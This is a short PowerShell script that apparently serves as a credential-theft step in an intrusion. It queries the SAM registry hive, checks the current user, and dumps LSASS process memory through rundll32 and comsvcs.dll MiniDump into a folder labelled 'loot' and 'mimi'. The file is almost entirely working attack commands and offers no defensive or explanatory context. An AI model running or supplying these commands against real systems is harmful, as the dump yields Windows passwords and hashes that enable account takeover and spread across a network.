$ErrorActionPreference='Continue'
"ARCH=$env:PROCESSOR_ARCHITECTURE"
"P1=" + (Get-Item C:\Windows\System32\rundll32.exe -EA 0).Length
"P2=" + (Get-Item C:\Windows\System32\reg.exe -EA 0).Length
& cmd.exe /c "C:\Windows\System32\reg.exe query hklm\sam" 2>&1 | Select -First 2
"RC1=$LASTEXITCODE"
& cmd.exe /c "C:\Windows\System32\whoami.exe" 2>&1
"RC2=$LASTEXITCODE"
"WHO=" + (whoami)
$p=(Get-Process lsass -EA 0).Id; "LSASS=$p"
& cmd.exe /c "C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p C:\Temp\loot\ws02\mimi\lsass.dmp full" 2>&1 | Out-String
"RC3=$LASTEXITCODE"
Start-Sleep 8
"DMP=" + (Get-Item C:\Temp\loot\ws02\mimi\lsass.dmp -EA 0).Length
